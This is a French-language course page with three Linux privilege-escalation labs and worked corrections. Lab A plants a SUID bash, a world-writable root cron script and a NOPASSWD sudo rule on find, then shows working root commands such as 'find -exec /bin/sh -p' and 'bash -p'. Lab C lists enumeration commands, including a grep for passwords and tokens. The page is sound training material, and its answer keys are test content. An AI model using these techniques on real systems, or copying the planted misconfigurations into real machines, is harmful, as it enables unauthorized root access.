# Labs de synthèse — les trois parcours du module

> Page d'accompagnement du module [02 — Linux : Privilege Escalation](README.md).
> Les fiches 2.1 à 2.10 apportent chacune un lab ciblé ; cette page propose les trois parcours
> complets annoncés dans le [plan du module](README.md#labs).

Les trois labs ci-dessous se font dans un ordre croissant d'autonomie : le premier donne trois
chemins et demande de les trier, le deuxième sort d'un conteneur, le troisième ne donne **aucun**
indice. Tous se font dans un conteneur ou une VM jetable — jamais sur la machine hôte, jamais sur une
machine qui ne vous appartient pas.

```mermaid
flowchart LR
    A["Lab A<br/>trier trois vecteurs"] --> B["Lab B<br/>sortir d'un conteneur"]
    B --> C["Lab C<br/>énumérer sans indice"]
    C --> D["rapport : preuve,<br/>remédiation, ordre"]
```

## Lab A — VM mal configurée : root en trois étapes

**Ce que ça travaille** : les trois vecteurs les plus fréquents d'un audit réel — une règle `sudo`
trop large, un binaire SUID, un job root sur un script modifiable — et le réflexe de les trier au
lieu de foncer sur le premier trouvé.

**Mise en place** — conteneur ou VM jetable. Le lab pose un SUID, une règle `sudo` et un job `cron`
root : sur l'hôte, cela revient à ouvrir trois portes.

```bash
sudo apt-get install -y cron sudo
sudo rm -rf /opt/privlabA /tmp/laba-proof.txt
sudo install -d -m 755 /opt/privlabA/scripts
sudo install -m 4755 /bin/bash /opt/privlabA/restore
printf '#!/bin/sh\nid > /tmp/laba-proof.txt\nchmod 644 /tmp/laba-proof.txt\n' | sudo tee /opt/privlabA/scripts/backup.sh
sudo chmod 777 /opt/privlabA/scripts/backup.sh
printf '* * * * * root /opt/privlabA/scripts/backup.sh\n' | sudo tee /etc/cron.d/laba
sudo chmod 644 /etc/cron.d/laba
printf 'openhands ALL=(root) NOPASSWD: /usr/bin/find\n' | sudo tee /etc/sudoers.d/laba
sudo chmod 440 /etc/sudoers.d/laba && sudo visudo -c
```

**Questions**

1. Quelle commande d'énumération fait apparaître les trois chemins d'un coup, sans les exploiter ?
2. Lequel des trois donne root avec `euid=0` mais sans changer l'`uid` ? Que prouve la différence ?
3. Lequel ne dépend ni d'une session ni d'un binaire : comment le prouver sans attendre une heure ?
4. Lequel est le plus « propre » à signaler dans un rapport, et pourquoi ?

<details>
<summary>Correction</summary>

**Question 1** — les trois sources d'un audit, en trois commandes :

```bash
sudo -l
find /opt/privlabA -perm -4000 -type f -printf '%M %p\n'
ls -l /etc/cron.d/laba /opt/privlabA/scripts/backup.sh
```

```text
    (root) NOPASSWD: /usr/bin/find
-rwsr-xr-x /opt/privlabA/restore
-rw-r--r-- 1 root root 78 /etc/cron.d/laba
-rwxrwxrwx 1 root root 96 /opt/privlabA/scripts/backup.sh
```

**Question 2 — le SUID :**

```bash
/opt/privlabA/restore -p -c 'id'
```

```text
uid=10001(openhands) gid=10001(openhands) euid=0(root) groups=10001(openhands),27(sudo)
```

L'`uid` reste 10001 et l'`euid` passe à 0 : c'est le noyau qui a élevé le processus, pas un
changement d'identité complet. Sans `-p`, bash abandonne l'euid et la même commande rend `uid=10001`
partout.

**Question 3 — le cron :**

```bash
sudo run-parts --test /etc/cron.d 2>/dev/null ; sleep 70 ; cat /tmp/laba-proof.txt
```

```text
uid=0(root) gid=0(root) groups=0(root)
```

Le fichier de preuve appartient à root (`ls -l`) : ce n'est pas mon processus qui l'a écrit. Pour ne
pas attendre, on peut aussi déclencher le script à la main en root — mais la preuve d'un job
planifié, c'est le fichier daté, pas le `cat` du script.

**Question 4 — la règle `sudo` :**

```bash
sudo find /tmp -maxdepth 0 -exec /bin/sh -p -c 'id' ';'
```

```text
uid=0(root) gid=0(root) groups=0(root)
```

C'est le chemin le plus propre à signaler : une règle `NOPASSWD` sur `find` autorise l'exécution
arbitraire (`-exec`), donc la règle équivaut à `ALL`. La remédiation est lisible — supprimer la règle
ou la borner (`sudoedit` sur un fichier précis) — et ne dépend d'aucun binaire système à patcher.

**Nettoyage** :

```bash
sudo rm -f /etc/cron.d/laba /etc/sudoers.d/laba /tmp/laba-proof.txt
sudo rm -rf /opt/privlabA
```

</details>

## Lab B — conteneur `--privileged` : sortie vers l'hôte

**Ce que ça travaille** : les quatre portes d'un conteneur (socket Docker, `--privileged`, montage de
`/`, `--pid=host`) et la différence entre voir un namespace et le lire.

Le parcours complet, ses variantes qui échouent et sa correction sont dans la fiche
[2.9 — Conteneurs et namespaces](09-conteneurs-et-namespaces.md#lab--évasion-dun-conteneur-de-test).
Il exige une machine avec Docker : c'est le seul lab du module qui ne se fait pas dans le conteneur
de cours, pour une raison évidente — on ne sort pas d'une boîte en restant dedans.

## Lab C — énumération à l'aveugle

**Ce que ça travaille** : la boucle du chapitre 2.1, sans filet. On ne donne pas la liste des
vecteurs : on donne une machine, un shell utilisateur, et une heure.

**Mise en place** — conteneur ou VM jetable, avec un compte non privilégié et deux ou trois
mauvaises configurations choisies par un tiers (ou par vous, la veille, et oubliées depuis).

**Règle du jeu**

1. Aucune commande d'exploit avant d'avoir écrit trois hypothèses classées par probabilité.
2. Chaque piste doit être **validée par une preuve** : sortie de commande, fichier, horodatage.
3. Une piste réfutée se note aussi : « SUID présent mais binaire légitime (`dpkg -S`), écarté ».
4. `linPEAS` sert de **contre-vérification** en fin de parcours, pas de point de départ. Sa sortie
   est une liste de pistes, pas un verdict : chaque ligne retenue doit être rejouée à la main.

**Questions**

1. Écris l'ordre d'énumération, du moins coûteux au plus coûteux, et justifie les trois premiers.
2. Quelles commandes produisent une preuve pour chacune des familles : identité, binaires spéciaux,
   tâches planifiées, services, secrets, noyau ?
3. Comment une piste « capabilities » se réfute-t-elle en une commande, et pourquoi est-ce
   fréquent ?
4. Que fais-tu d'un `linPEAS` qui annonce « noyau vulnérable » ?

<details>
<summary>Correction</summary>

**Question 1 — l'ordre** : identité (`id`, `sudo -l`, groupes) d'abord, parce qu'il coûte une seconde
et oriente tout le reste ; permissions et binaires spéciaux ensuite (`find -perm`), parce qu'ils
donnent les vecteurs les plus fréquents ; tâches planifiées et services après, parce qu'ils demandent
de lire des fichiers ; secrets et noyau en dernier, parce qu'ils demandent du temps et du jugement.

**Question 2 — les preuves par famille :**

```bash
id ; sudo -l
find / -xdev \( -perm -4000 -o -perm -2000 \) -type f -printf '%M %u %p\n' 2>/dev/null
sudo getcap -r / 2>/dev/null | sort
ls -l /etc/cron.d/ ; sudo grep -h '^[^#]' /etc/cron.d/* 2>/dev/null
sudo grep -rl '^ExecStart' /etc/systemd/system /lib/systemd/system 2>/dev/null | head
grep -rn 'password\|token' --include='*.env' --include='*.yml' /opt /srv 2>/dev/null | head
uname -r ; sudo --version | head -1
```

Chaque ligne produit une sortie datée et copiable : c'est ce qui distingue une preuve d'une
impression.

**Question 3 — la capabilities refusée :**

```bash
sudo getcap /chemin/binaire
```

```text
/chemin/binaire cap_setuid=p
```

Le suffixe `=p` sans `e` : le droit existe mais n'est pas effectif, et un interpréteur ne le remonte
pas. C'est fréquent parce qu'on copie un binaire sans ses attributs ou qu'on pose la capability à la
main sans réfléchir aux ensembles. La réfutation tient en une commande et une lecture de suffixe.

**Question 4 — le faux positif de `linPEAS` :**

« Noyau `6.8`, plage affectée `5.8`–`5.16.11` : faux positif. » Un scanner compare `uname -r` à une
plage amont ; il ignore la révision de distribution et les correctifs rétroportés. La réponse se
construit avec `uname -r`, la fiche du paquet et, si le doute reste, une sonde non destructive
(voir [2.8](08-noyau-et-binaires.md#exploitation-pas-à-pas)).

</details>

## Le réflexe de fin de module

Sur n'importe quelle machine, les six questions du chapitre 2.1 suffisent à produire un rapport
utilisable : qui suis-je, où puis-je écrire, qu'est-ce qui tourne avec plus de droits que moi,
qu'est-ce qui s'exécute sans moi, qu'est-ce qui est lisible et ne devrait pas l'être, et quelle
version de noyau je regarde. Le reste — exploitation, remédiation — n'est que la conséquence de ces
six réponses.
